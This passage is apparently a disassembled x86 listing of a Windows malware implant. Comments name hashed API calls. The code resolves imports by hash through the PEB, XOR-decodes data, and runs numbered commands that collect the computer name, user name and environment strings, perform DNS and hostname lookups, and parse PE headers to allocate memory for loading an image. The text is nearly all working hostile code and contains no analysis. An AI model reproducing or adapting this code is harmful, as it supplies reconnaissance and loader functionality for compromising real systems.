    mov eax, dword ptr [esp + 0x15c]
.L1c34:
    test eax, eax
.L1c36:
    je .L1dff
.L1c3c:
    mov edx, dword ptr fs:[0x18]
.L1c43:
    mov dword ptr [esp + 8], eax
.L1c47:
    mov dword ptr [esp + 4], 0
.L1c4f:
    mov eax, dword ptr [edx + 0x30]
.L1c52:
    mov eax, dword ptr [eax + 0x18]
.L1c55:
    mov dword ptr [esp], eax
.L1c58:
    call dword ptr [esp + 0xc4]
.L1c5f:
    sub esp, 0xc
.L1c62:
    mov dword ptr [esp], 0
.L1c69:
    call dword ptr [esp + 0xc0]
.L1c70:
    sub esp, 4
.L1c73:
    add esp, 0x32c
.L1c79:
    pop ebx
.L1c7a:
    pop esi
.L1c7b:
    pop edi
.L1c7c:
    pop ebp
.L1c7d:
    ret
.L1c7e:
    lea edx, [eax - 1]
.L1c81:
    cmp edx, 1
.L1c84:
    jbe .L1ec3
.L1c8a:
    cmp eax, 3
.L1c8d:
    je .L1f3c
.L1c93:
    mov edx, dword ptr [esi + 0x10]
.L1c96:
    test edx, edx
.L1c98:
    je .L1a05
.L1c9e:
    mov ecx, dword ptr [esi + 0xc]
.L1ca1:
    test ecx, ecx
.L1ca3:
    je short .L1cc3
.L1ca5:
    xor eax, eax
.L1ca7:
    jmp short .L1cb3
.L1ca9:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1cb0:
    mov edx, dword ptr [esi + 0x10]
.L1cb3:
    xor byte ptr [edx + eax], cl
.L1cb6:
    mov ecx, dword ptr [esi + 0xc]
.L1cb9:
    add eax, 1
.L1cbc:
    cmp ecx, eax
.L1cbe:
    ja short .L1cb0
.L1cc0:
    mov eax, dword ptr [esi + 8]
.L1cc3:
    cmp eax, 4
.L1cc6:
    je .L207c
.L1ccc:
    lea edx, [eax - 5]
.L1ccf:
    cmp edx, 1
.L1cd2:
    jbe .L1fd3
.L1cd8:
    cmp eax, 7
.L1cdb:
    jne .L1a05
.L1ce1:
    mov eax, dword ptr [esp + 0x64]
.L1ce5:
    mov dword ptr [esp + 4], 0x1eb88720   /* API hash 0x1eb88720 -> GetEnvironmentStringsA */
.L1ced:
    mov dword ptr [esp], ebx
.L1cf0:
    mov dword ptr [esp + 8], eax
.L1cf4:
    call .Lfa0
.L1cf9:
    mov dword ptr [esp + 4], 0x218882e6   /* API hash 0x218882e6 -> FreeEnvironmentStringsA */
.L1d01:
    mov dword ptr [esp + 0x94], eax
.L1d08:
    mov eax, dword ptr [esp + 0x64]
.L1d0c:
    mov dword ptr [esp], ebx
.L1d0f:
    mov dword ptr [esp + 8], eax
.L1d13:
    call .Lfa0
.L1d18:
    mov dword ptr [esp + 0x98], eax
.L1d1f:
    call dword ptr [esp + 0x94]
.L1d26:
    mov ebp, eax
.L1d28:
    test eax, eax
.L1d2a:
    je .L1a05
.L1d30:
    cmp byte ptr [eax], 0
.L1d33:
    mov edi, eax
.L1d35:
    jne short .L1d51
.L1d37:
    jmp short .L1d96
.L1d39:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1d40:
    mov dword ptr [esp], edi
.L1d43:
    call .L2420
.L1d48:
    lea edi, [edi + eax + 1]
.L1d4c:
    cmp byte ptr [edi], 0
.L1d4f:
    je short .L1d96
.L1d51:
    mov eax, dword ptr [esi + 0x10]
.L1d54:
    mov dword ptr [esp], edi
.L1d57:
    mov dword ptr [esp + 4], eax
.L1d5b:
    call .L2450
.L1d60:
    test eax, eax
.L1d62:
    je short .L1d40
.L1d64:
    mov dword ptr [esp + 0x2c], eax
.L1d68:
    mov eax, dword ptr [esi + 0x10]
.L1d6b:
    mov dword ptr [esp], eax
.L1d6e:
    call .L2420
.L1d73:
    mov edx, dword ptr [esp + 0x2c]
.L1d77:
    lea edi, [edx + eax + 1]
.L1d7b:
    mov dword ptr [esp], edi
.L1d7e:
    call .L2420
.L1d83:
    mov dword ptr [esp], edi
.L1d86:
    mov dword ptr [esp + 4], eax
.L1d8a:
    call .L1610
.L1d8f:
    mov dword ptr [esp + 0x15c], eax
.L1d96:
    mov dword ptr [esp], ebp
.L1d99:
    call dword ptr [esp + 0x98]
.L1da0:
    sub esp, 4
.L1da3:
    jmp .L1a05
.L1da8:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1daf:
    nop
.L1db0:
    mov dword ptr [esp + 4], edx
.L1db4:
    mov dword ptr [esp + 8], eax
.L1db8:
    mov dword ptr [esp], ebx
.L1dbb:
    call .Ldb0
.L1dc0:
    jmp .L19fa
.L1dc5:
    mov edx, dword ptr [esp + 0x17c]
.L1dcc:
    mov eax, dword ptr [esp + 0x180]
.L1dd3:
    mov dword ptr [esp + 4], 8
.L1ddb:
    lea eax, [edx + eax - 8]
.L1ddf:
    mov dword ptr [esp], eax
.L1de2:
    call .L1610
.L1de7:
    mov dword ptr [esp + 0x2c], 8
.L1def:
    mov edx, dword ptr [esp + 0x15c]
.L1df6:
    mov dword ptr [esp + 0x30], eax
.L1dfa:
    jmp .L1a2b
.L1dff:
    mov ebx, dword ptr [esp + 0x30]
.L1e03:
    mov eax, dword ptr fs:[0x18]
.L1e09:
    mov dword ptr [esp + 8], ebx
.L1e0d:
    mov dword ptr [esp + 4], 0
.L1e15:
    mov eax, dword ptr [eax + 0x30]
.L1e18:
    mov eax, dword ptr [eax + 0x18]
.L1e1b:
    mov dword ptr [esp], eax
.L1e1e:
    call dword ptr [esp + 0xc4]
.L1e25:
    sub esp, 0xc
.L1e28:
    mov eax, dword ptr [esp + 0x15c]
.L1e2f:
    jmp .L1c3c
.L1e34:
    lea eax, [edx + eax - 0x10]
.L1e38:
    jmp .L1b29
.L1e3d:
    mov ebp, dword ptr [esp + 0x17c]
.L1e44:
    mov edx, dword ptr [esp + 0x180]
.L1e4b:
    lea ecx, [ebp + edx - 8]
.L1e4f:
    mov ebp, dword ptr [esp + 0x2c]
.L1e53:
    mov dword ptr [esp + 0x38], ecx
.L1e57:
    test ebp, ebp
.L1e59:
    jle short .L1eab
.L1e5b:
    mov eax, ecx
.L1e5d:
    mov edx, ecx
.L1e5f:
    mov ecx, ebp
.L1e61:
    mov dword ptr [esp + 0x3c], esi
.L1e65:
    add ecx, eax
.L1e67:
    xor ebp, ebp
.L1e69:
    xor eax, eax
.L1e6b:
    mov esi, ecx
.L1e6d:
    mov ecx, edi
.L1e6f:
    movzx edi, byte ptr [esp + 0x37]
.L1e74:
    jmp short .L1e88
.L1e76:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1e7d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L1e80:
    movzx ecx, byte ptr [esp + eax + 0x190]
.L1e88:
    add eax, 1
.L1e8b:
    xor byte ptr [edx], cl
.L1e8d:
    cmp eax, 4
.L1e90:
    cmove eax, ebp
.L1e93:
    add edx, 1
.L1e96:
    cmp esi, edx
.L1e98:
    jne short .L1e80
.L1e9a:
    mov eax, edi
.L1e9c:
    mov esi, dword ptr [esp + 0x3c]
.L1ea0:
    mov byte ptr [esp + 0x37], al
.L1ea4:
    mov eax, dword ptr [esp + 0x188]
.L1eab:
    mov edi, dword ptr [esp + 0x2c]
.L1eaf:
    mov edx, dword ptr [esp + 0x18c]
.L1eb6:
    mov dword ptr [esp + 0x10], edi
.L1eba:
    mov edi, dword ptr [esp + 0x38]
.L1ebe:
    jmp .L1a65
.L1ec3:
    mov eax, dword ptr [esp + 0x64]
.L1ec7:
    mov dword ptr [esp + 4], 0xe1d4e82b   /* API hash 0xe1d4e82b -> GetComputerNameExA */
.L1ecf:
    mov dword ptr [esp], ebx
.L1ed2:
    mov dword ptr [esp + 8], eax
.L1ed6:
    call .Lfa0
.L1edb:
    mov dword ptr [esp + 4], 0x104
.L1ee3:
    mov dword ptr [esp], 0
.L1eea:
    mov dword ptr [esp + 0xb0], eax
.L1ef1:
    call .L1610
.L1ef6:
    xor edx, edx
.L1ef8:
    lea ecx, [esp + 0x190]
.L1eff:
    mov dword ptr [esp + 0x190], 0x104
.L1f0a:
    cmp dword ptr [esi + 8], 1
.L1f0e:
    mov dword ptr [esp + 0x15c], eax
.L1f15:
    sete dl
.L1f18:
    mov dword ptr [esp + 8], ecx
.L1f1c:
    add edx, 1
.L1f1f:
    mov dword ptr [esp + 4], eax
.L1f23:
    mov dword ptr [esp], edx
.L1f26:
    call dword ptr [esp + 0xb0]
.L1f2d:
    sub esp, 0xc
.L1f30:
    mov eax, dword ptr [esp + 0x15c]
.L1f37:
    jmp .L1a0c
.L1f3c:
    lea eax, [esp + 0x190]
.L1f43:
    mov dword ptr [esp], ebx
.L1f46:
    mov dword ptr [esp + 8], 0
.L1f4e:
    mov dword ptr [esp + 4], eax
.L1f52:
    mov dword ptr [esp + 0x190], 0x61766461   /* literal "adva" */
.L1f5d:
    mov dword ptr [esp + 0x194], 0x32336970   /* literal "pi32" */
.L1f68:
    mov byte ptr [esp + 0x198], 0
.L1f70:
    call .Le60
.L1f75:
    mov dword ptr [esp + 0x6c], eax
.L1f79:
    test eax, eax
.L1f7b:
    je .L1a05
.L1f81:
    mov dword ptr [esp + 8], eax
.L1f85:
    mov dword ptr [esp + 4], 0x81b69007   /* API hash 0x81b69007 -> GetUserNameA */
.L1f8d:
    mov dword ptr [esp], ebx
.L1f90:
    call .Lfa0
.L1f95:
    mov dword ptr [esp + 4], 0x104
.L1f9d:
    mov dword ptr [esp], 0
.L1fa4:
    mov dword ptr [esp + 0x78], eax
.L1fa8:
    call .L1610
.L1fad:
    lea edx, [esp + 0x48]
.L1fb1:
    mov dword ptr [esp + 0x48], 0x104
.L1fb9:
    mov dword ptr [esp + 0x15c], eax
.L1fc0:
    mov dword ptr [esp + 4], edx
.L1fc4:
    mov dword ptr [esp], eax
.L1fc7:
    call dword ptr [esp + 0x78]
.L1fcb:
    sub esp, 8
.L1fce:
    jmp .L1a05
.L1fd3:
    lea eax, [esp + 0x190]
.L1fda:
    mov dword ptr [esp], ebx
.L1fdd:
    mov edi, 0x6970
.L1fe2:
    mov dword ptr [esp + 8], 0
.L1fea:
    mov dword ptr [esp + 4], eax
.L1fee:
    mov dword ptr [esp + 0x190], 0x61736e64   /* literal "dnsa" */
.L1ff9:
    mov word ptr [esp + 0x194], di
.L2001:
    mov byte ptr [esp + 0x196], 0
.L2009:
    call .Le60
.L200e:
    mov dword ptr [esp + 4], 0xf9ca48e2   /* API hash 0xf9ca48e2 -> DnsQuery_A */
.L2016:
    mov dword ptr [esp + 8], eax
.L201a:
    mov dword ptr [esp], ebx
.L201d:
    mov dword ptr [esp + 0x74], eax
.L2021:
    call .Lfa0
.L2026:
    mov dword ptr [esp + 4], 0x1d49c73a   /* API hash 0x1d49c73a -> DnsFree */
.L202e:
    mov dword ptr [esp + 0x8c], eax
.L2035:
    mov eax, dword ptr [esp + 0x74]
.L2039:
    mov dword ptr [esp], ebx
.L203c:
    mov dword ptr [esp + 8], eax
.L2040:
    call .Lfa0
.L2045:
    cmp dword ptr [esi + 8], 6
.L2049:
    mov edx, 0x10
.L204e:
    mov dword ptr [esp + 0x90], eax
.L2055:
    mov eax, 5
.L205a:
    cmove eax, edx
.L205d:
    mov edx, dword ptr [esi + 0x10]
.L2060:
    mov dword ptr [esp], ebx
.L2063:
    mov dword ptr [esp + 8], edx
.L2067:
    mov dword ptr [esp + 4], eax
.L206b:
    call .Leb0
.L2070:
    mov dword ptr [esp + 0x15c], eax
.L2077:
    jmp .L1a0c
.L207c:
    lea eax, [esp + 0x48]
.L2080:
    mov dword ptr [esp], ebx
.L2083:
    mov ebp, 0x3233
.L2088:
    mov dword ptr [esp + 8], 0
.L2090:
    mov dword ptr [esp + 4], eax
.L2094:
    mov dword ptr [esp + 0x48], 0x5f327377   /* literal "ws2_" */
.L209c:
    mov word ptr [esp + 0x4c], bp
.L20a1:
    mov byte ptr [esp + 0x4e], 0
.L20a6:
    call .Le60
.L20ab:
    mov dword ptr [esp + 4], 0x5470cdbf   /* API hash 0x5470cdbf -> WSAStartup */
.L20b3:
    mov dword ptr [esp + 8], eax
.L20b7:
    mov dword ptr [esp], ebx
.L20ba:
    mov dword ptr [esp + 0x70], eax
.L20be:
    call .Lfa0
.L20c3:
    mov dword ptr [esp + 4], 0x2d595d7c   /* API hash 0x2d595d7c -> WSACleanup; literal "|]Y-" */
.L20cb:
    mov dword ptr [esp + 0x7c], eax
.L20cf:
    mov eax, dword ptr [esp + 0x70]
.L20d3:
    mov dword ptr [esp], ebx
.L20d6:
    mov dword ptr [esp + 8], eax
.L20da:
    call .Lfa0
.L20df:
    mov dword ptr [esp + 4], 0x33aefb42   /* API hash 0x33aefb42 -> gethostbyname */
.L20e7:
    mov dword ptr [esp + 0x80], eax
.L20ee:
    mov eax, dword ptr [esp + 0x70]
.L20f2:
    mov dword ptr [esp], ebx
.L20f5:
    mov dword ptr [esp + 8], eax
.L20f9:
    call .Lfa0
.L20fe:
    mov dword ptr [esp + 4], 0xc8fb9a2c   /* API hash 0xc8fb9a2c -> inet_ntoa */
.L2106:
    mov dword ptr [esp + 0x84], eax
.L210d:
    mov eax, dword ptr [esp + 0x70]
.L2111:
    mov dword ptr [esp], ebx
.L2114:
    mov dword ptr [esp + 8], eax
.L2118:
    call .Lfa0
.L211d:
    mov dword ptr [esp], 0x202
.L2124:
    mov dword ptr [esp + 0x88], eax
.L212b:
    lea eax, [esp + 0x190]
.L2132:
    mov dword ptr [esp + 4], eax
.L2136:
    call dword ptr [esp + 0x7c]
.L213a:
    sub esp, 8
.L213d:
    test eax, eax
.L213f:
    jne short .L218a
.L2141:
    mov eax, dword ptr [esi + 0x10]
.L2144:
    mov dword ptr [esp], eax
.L2147:
    call dword ptr [esp + 0x84]
.L214e:
    sub esp, 4
.L2151:
    test eax, eax
.L2153:
    je short .L218a
.L2155:
    mov eax, dword ptr [eax + 0xc]
.L2158:
    mov eax, dword ptr [eax]
.L215a:
    test eax, eax
.L215c:
    je short .L218a
.L215e:
    mov eax, dword ptr [eax]
.L2160:
    mov dword ptr [esp], eax
.L2163:
    call dword ptr [esp + 0x88]
.L216a:
    sub esp, 4
.L216d:
    mov edi, eax
.L216f:
    mov dword ptr [esp], eax
.L2172:
    call .L2420
.L2177:
    mov dword ptr [esp], edi
.L217a:
    mov dword ptr [esp + 4], eax
.L217e:
    call .L1610
.L2183:
    mov dword ptr [esp + 0x15c], eax
.L218a:
    call dword ptr [esp + 0x80]
.L2191:
    mov eax, dword ptr [esp + 0x15c]
.L2198:
    jmp .L1a0c
.L219d:
    nop
.L219e:
    nop
.L219f:
    nop
.L21a0:
    push ebp
.L21a1:
    push edi
.L21a2:
    push esi
.L21a3:
    push ebx
.L21a4:
    sub esp, 0x3c
.L21a7:
    mov ebp, dword ptr [esp + 0x60]
.L21ab:
    mov edi, dword ptr [esp + 0x50]
.L21af:
    mov esi, dword ptr [esp + 0x54]
.L21b3:
    mov ebx, dword ptr [esp + 0x64]
.L21b7:
    mov edx, dword ptr [ebp + 0x128]
.L21bd:
    test edx, edx
.L21bf:
    jne short .L21d8
.L21c1:
    mov eax, dword ptr [esi]
.L21c3:
    test eax, eax
.L21c5:
    je .L2270
.L21cb:
    add esp, 0x3c
.L21ce:
    pop ebx
.L21cf:
    pop esi
.L21d0:
    pop edi
.L21d1:
    pop ebp
.L21d2:
    ret
.L21d3:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L21d7:
    nop
.L21d8:
    mov dword ptr [esp + 8], 1
.L21e0:
    mov eax, dword ptr [ebp + 0x12c]
.L21e6:
    mov dword ptr [esp], ebp
.L21e9:
    mov dword ptr [esp + 4], eax
.L21ed:
    call .Le60
.L21f2:
    mov dword ptr [edi], eax
.L21f4:
    add eax, dword ptr [eax + 0x3c]
.L21f7:
    mov ecx, dword ptr [eax + 0x50]
.L21fa:
    mov edx, dword ptr [eax + 0x2c]
.L21fd:
    mov eax, dword ptr [eax + 0x1c]
.L2200:
    mov dword ptr [ebx + 0x38], edx
.L2203:
    mov dword ptr [ebx + 0x34], eax
.L2206:
    mov dword ptr [ebx + 0x30], ecx
.L2209:
    mov dword ptr [esp + 4], ecx
.L220d:
    mov eax, dword ptr [edi]
.L220f:
    mov dword ptr [esp + 0x28], ecx
.L2213:
    mov dword ptr [esp], eax
.L2216:
    call .L1610
.L221b:
    mov dword ptr [ebx + 0x2c], eax
.L221e:
    mov eax, dword ptr [edi]
.L2220:
    test eax, eax
.L2222:
    je short .L21c1
.L2224:
    mov dword ptr [ebx + 0x28], eax
.L2227:
    lea eax, [esp + 0x2c]
.L222b:
    mov dword ptr [esp + 0x14], eax
.L222f:
    lea eax, [esp + 0x28]
.L2233:
    mov dword ptr [esp + 0x10], 4
.L223b:
    mov dword ptr [esp + 0xc], eax
.L223f:
    mov dword ptr [esp + 8], edi
.L2243:
    mov dword ptr [esp + 4], 0xffffffff
.L224b:
    mov dword ptr [esp], ebp
.L224e:
    mov dword ptr [esp + 0x2c], 0
.L2256:
    call .L2950
.L225b:
    test eax, eax
.L225d:
    jne short .L2270
.L225f:
    mov eax, dword ptr [edi]
.L2261:
    mov dword ptr [esi], eax
.L2263:
    test eax, eax
.L2265:
    jne .L21cb
.L226b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L226f:
    nop
.L2270:
    mov eax, dword ptr [ebp]
.L2273:
    mov dword ptr [esp + 4], 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L227b:
    mov dword ptr [esp], ebp
.L227e:
    mov dword ptr [esp + 8], eax
.L2282:
    call .Lfa0
.L2287:
    mov dword ptr [ebp + 0xa4], eax
.L228d:
    mov dword ptr [esp + 8], 1
.L2295:
    mov dword ptr [esp + 4], 0
.L229d:
    mov dword ptr [esp], eax
.L22a0:
    call .L1520
.L22a5:
    mov word ptr [ebp + 0xa8], ax
.L22ac:
    mov eax, dword ptr [ebp + 0xa4]
.L22b2:
    mov dword ptr [esp], eax
.L22b5:
    call .L11d0
.L22ba:
    mov dword ptr [ebp + 0xac], eax
.L22c0:
    mov eax, dword ptr [esp + 0x5c]
.L22c4:
    mov dword ptr [esp + 0x18], 4
.L22cc:
    mov dword ptr [esp + 0x10], eax
.L22d0:
    mov eax, dword ptr [esp + 0x58]
.L22d4:
    mov dword ptr [esp + 0x14], 0x3000
.L22dc:
    mov dword ptr [esp + 0xc], 0
.L22e4:
    mov dword ptr [esp + 8], eax
.L22e8:
    mov dword ptr [esp + 4], 0xffffffff
.L22f0:
    mov dword ptr [esp], ebp
.L22f3:
    call .L2740
.L22f8:
    test eax, eax
.L22fa:
    jne .L21cb
.L2300:
    mov eax, dword ptr [esp + 0x58]
.L2304:
    mov eax, dword ptr [eax]
.L2306:
    mov dword ptr [esi], eax
.L2308:
    add esp, 0x3c
.L230b:
    pop ebx
.L230c:
    pop esi
.L230d:
    pop edi
.L230e:
    pop ebp
.L230f:
    ret
.L2310:
    push ebp
.L2311:
    xor ecx, ecx
.L2313:
    push edi
.L2314:
    push esi
.L2315:
    push ebx
.L2316:
    sub esp, 0xc
.L2319:
    mov eax, dword ptr [esp + 0x20]
.L231d:
    test eax, eax
.L231f:
    je short .L237d
.L2321:
    lea edx, [eax + 1]
.L2324:
    movzx eax, byte ptr [eax]
.L2327:
    test al, al
.L2329:
    je short .L237d
.L232b:
    xor ecx, ecx
.L232d:
    xor ebx, ebx
.L232f:
    mov ebp, edx
.L2331:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2338:
    mov edx, eax
.L233a:
    mov esi, ecx
.L233c:
    mov edi, ebx
.L233e:
    add ebp, 1
.L2341:
    shl esi, 4
.L2344:
    and edx, 0xf
.L2347:
    shld edi, ecx, 4
.L234b:
    mov byte ptr [esp], dl
.L234e:
    mov edx, eax
.L2350:
    sar al, 3
.L2353:
    sar dl, 6
.L2356:
    and eax, 8
.L2359:
    add dl, byte ptr [esp]
.L235c:
    or eax, edx
.L235e:
    movsx eax, al
.L2361:
    cdq
.L2362:
    mov dword ptr [esp], eax
.L2365:
    or eax, esi
.L2367:
    mov dword ptr [esp + 4], edx
.L236b:
    mov ecx, eax
.L236d:
    mov eax, dword ptr [esp + 4]
.L2371:
    or eax, edi
.L2373:
    mov ebx, eax
.L2375:
    movzx eax, byte ptr [ebp - 1]
.L2379:
    test al, al
.L237b:
    jne short .L2338
.L237d:
    add esp, 0xc
.L2380:
    mov eax, ecx
.L2382:
    pop ebx
.L2383:
    pop esi
.L2384:
    pop edi
.L2385:
    pop ebp
.L2386:
    ret
.L2387:
    nop
.L2388:
    nop
.L2389:
    nop
.L238a:
    nop
.L238b:
    nop
.L238c:
    nop
.L238d:
    nop
.L238e:
    nop
.L238f:
    nop
.L2390:
    push edi
.L2391:
    push esi
.L2392:
    mov eax, dword ptr [esp + 0xc]
.L2396:
    mov esi, dword ptr [esp + 0x10]
.L239a:
    mov ecx, dword ptr [esp + 0x14]
.L239e:
    test eax, eax
.L23a0:
    je short .L23c0
.L23a2:
    test esi, esi
.L23a4:
    je short .L23c0
.L23a6:
    lea edx, [eax + ecx]
.L23a9:
    mov edi, eax
.L23ab:
    test ecx, ecx
.L23ad:
    je short .L23b5
.L23af:
    nop
.L23b0:
    movsb
.L23b1:
    cmp edi, edx
.L23b3:
    jne short .L23b0
.L23b5:
    pop esi
.L23b6:
    pop edi
.L23b7:
    ret
.L23b8:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L23bf:
    nop
.L23c0:
    xor eax, eax
.L23c2:
    pop esi
.L23c3:
    pop edi
.L23c4:
    ret
.L23c5:
    nop
.L23c6:
    nop
.L23c7:
    nop
.L23c8:
    nop
.L23c9:
    nop
.L23ca:
    nop
.L23cb:
    nop
.L23cc:
    nop
.L23cd:
    nop
.L23ce:
    nop
.L23cf:
    nop
.L23d0:
    push esi
.L23d1:
    xor eax, eax
.L23d3:
    push ebx
.L23d4:
    mov ebx, dword ptr [esp + 0xc]
.L23d8:
    mov esi, dword ptr [esp + 0x10]
.L23dc:
    test ebx, ebx
.L23de:
    je short .L2408
.L23e0:
    test esi, esi
.L23e2:
    jne short .L23f7
.L23e4:
    jmp short .L2408
.L23e6:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L23ed:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L23f0:
    add eax, 1
.L23f3:
    cmp dl, cl
.L23f5:
    jne short .L2410
.L23f7:
    movzx edx, byte ptr [ebx + eax]
.L23fb:
    movzx ecx, byte ptr [esi + eax]
.L23ff:
    test dl, dl
.L2401:
    jne short .L23f0
.L2403:
    movzx eax, cl
.L2406:
    neg eax
.L2408:
    pop ebx
.L2409:
    pop esi
.L240a:
    ret
.L240b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L240f:
    nop
.L2410:
    movzx eax, dl
.L2413:
    pop ebx
.L2414:
    pop esi
.L2415:
    sub eax, ecx
.L2417:
    ret
.L2418:
    nop
.L2419:
    nop
.L241a:
    nop
.L241b:
    nop
.L241c:
    nop
.L241d:
    nop
.L241e:
    nop
.L241f:
    nop
.L2420:
    mov edx, dword ptr [esp + 4]
.L2424:
    xor eax, eax
.L2426:
    test edx, edx
.L2428:
    je short .L2440
.L242a:
    cmp byte ptr [edx], 0
.L242d:
    je short .L2448
.L242f:
    nop
.L2430:
    add eax, 1
.L2433:
    cmp byte ptr [edx + eax], 0
.L2437:
    jne short .L2430
.L2439:
    ret
.L243a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2440:
    ret
.L2441:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2448:
    ret
.L2449:
    nop
.L244a:
    nop
.L244b:
    nop
.L244c:
    nop
.L244d:
    nop
.L244e:
    nop
.L244f:
    nop
.L2450:
    push esi
.L2451:
    push ebx
.L2452:
    mov ecx, dword ptr [esp + 0xc]
.L2456:
    mov ebx, dword ptr [esp + 0x10]
.L245a:
    test ecx, ecx
.L245c:
    je short .L24a0
.L245e:
    test ebx, ebx
.L2460:
    je short .L24a0
.L2462:
    movzx esi, byte ptr [ebx]
.L2465:
    mov eax, ecx
.L2467:
    mov edx, esi
.L2469:
    test dl, dl
.L246b:
    jne short .L2473
.L246d:
    jmp short .L249a
.L246f:
    nop
.L2470:
    add ecx, 1
.L2473:
    movzx eax, byte ptr [ecx]
.L2476:
    test al, al
.L2478:
    je short .L24a0
.L247a:
    mov edx, esi
.L247c:
    cmp dl, al
.L247e:
    jne short .L2470
.L2480:
    xor eax, eax
.L2482:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2488:
    cmp byte ptr [ecx + eax], dl
.L248b:
    jne short .L2470
.L248d:
    add eax, 1
.L2490:
    movzx edx, byte ptr [ebx + eax]
.L2494:
    test dl, dl
.L2496:
    jne short .L2488
.L2498:
    mov eax, ecx
.L249a:
    pop ebx
.L249b:
    pop esi
.L249c:
    ret
.L249d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L24a0:
    xor eax, eax
.L24a2:
    pop ebx
.L24a3:
    pop esi
.L24a4:
    ret
.L24a5:
    nop
.L24a6:
    nop
.L24a7:
    nop
.L24a8:
    nop
.L24a9:
    nop
.L24aa:
    nop
.L24ab:
    nop
.L24ac:
    nop
.L24ad:
    nop
.L24ae:
    nop
.L24af:
    nop
.L24b0:
    mov eax, dword ptr [esp + 4]
.L24b4:
    test eax, eax
.L24b6:
    je short .L24c0
.L24b8:
    .byte 0xe9,0x13,0x00,0x00,0x00   /* jmp 0x24d0 */
.L24bd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L24c0:
    xor eax, eax
.L24c2:
    ret
.L24c3:
    nop
.L24c4:
    nop
.L24c5:
    nop
.L24c6:
    nop
.L24c7:
    nop
.L24c8:
    nop
.L24c9:
    nop
.L24ca:
    nop
.L24cb:
    nop
.L24cc:
    nop
.L24cd:
    nop
.L24ce:
    nop
.L24cf:
    nop
.L24d0:
    cmp word ptr [eax], 0
.L24d4:
    je short .L2515
.L24d6:
    xor edx, edx
.L24d8:
    jmp short .L2500
.L24da:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L24e0:
    cmp word ptr [eax + edx*2 + 4], 0
.L24e6:
    lea ecx, [edx + 2]
.L24e9:
    je short .L250b
.L24eb:
    cmp word ptr [eax + edx*2 + 6], 0
.L24f1:
    lea ecx, [edx + 3]
.L24f4:
    je short .L250b
.L24f6:
    add edx, 4
.L24f9:
    cmp word ptr [eax + edx*2], 0
.L24fe:
    je short .L2510
.L2500:
    cmp word ptr [eax + edx*2 + 2], 0
.L2506:
    lea ecx, [edx + 1]
.L2509:
    jne short .L24e0
.L250b:
    mov eax, ecx
.L250d:
    ret
.L250e:
    .byte 0x66,0x90   /* nop */
.L2510:
    mov ecx, edx
.L2512:
    mov eax, ecx
.L2514:
    ret
.L2515:
    xor ecx, ecx
.L2517:
    jmp short .L250b
.L2519:
    nop
.L251a:
    nop
.L251b:
    nop
.L251c:
    nop
.L251d:
    nop
.L251e:
    nop
.L251f:
    nop
.L2520:
    push ebp
.L2521:
    push edi
.L2522:
    push esi
.L2523:
    push ebx
.L2524:
    sub esp, 0x1c
.L2527:
    mov ebp, dword ptr [esp + 0x34]
.L252b:
    mov esi, dword ptr [esp + 0x30]
.L252f:
    mov dword ptr [esp + 4], 0x34
.L2537:
    mov dword ptr [esp], 0
.L253e:
    call .L1610
.L2543:
    mov edx, dword ptr [ebp + 4]
.L2546:
    mov ebx, eax
.L2548:
    mov eax, dword ptr [ebp]
.L254b:
    mov dword ptr [ebx + 4], edx
.L254e:
    mov dword ptr [ebx], eax
.L2550:
    mov eax, dword ptr [ebp + 8]
.L2553:
    mov dword ptr [ebx + 8], eax
.L2556:
    mov eax, dword ptr [ebp + 0xc]
.L2559:
    mov dword ptr [ebx + 0xc], eax
.L255c:
    test eax, eax
.L255e:
    jne .L2660
.L2564:
    mov edi, 0x11
.L2569:
    add edi, ebp
.L256b:
    mov eax, dword ptr [edi]
.L256d:
    mov dword ptr [ebx + 0x14], eax
.L2570:
    mov eax, dword ptr [edi + 4]
.L2573:
    mov dword ptr [ebx + 0x18], eax
.L2576:
    mov eax, dword ptr [edi + 8]
.L2579:
    mov dword ptr [ebx + 0x1c], eax
.L257c:
    test eax, eax
.L257e:
    jne .L2638
.L2584:
    mov eax, 0xd
.L2589:
    add edi, eax
.L258b:
    mov eax, dword ptr [edi]
.L258d:
    mov dword ptr [ebx + 0x24], eax
.L2590:
    test eax, eax
.L2592:
    jne short .L2610
.L2594:
    mov eax, 5
.L2599:
    add edi, eax
.L259b:
    mov eax, dword ptr [edi]
.L259d:
    mov dword ptr [ebx + 0x2c], eax
.L25a0:
    test eax, eax
.L25a2:
    jne short .L25d8
.L25a4:
    movzx eax, byte ptr [edi + 5]
.L25a8:
    mov dword ptr [esi + 0x128], eax
.L25ae:
    test eax, eax
.L25b0:
    je short .L25cb
.L25b2:
    mov edx, 6
.L25b7:
    add edx, edi
.L25b9:
    mov dword ptr [esp + 4], eax
.L25bd:
    mov dword ptr [esp], edx
.L25c0:
    call .L1610
.L25c5:
    mov dword ptr [esi + 0x12c], eax
.L25cb:
    add esp, 0x1c
.L25ce:
    mov eax, ebx
.L25d0:
    pop ebx
.L25d1:
    pop esi
.L25d2:
    pop edi
.L25d3:
    pop ebp
.L25d4:
    ret
.L25d5:
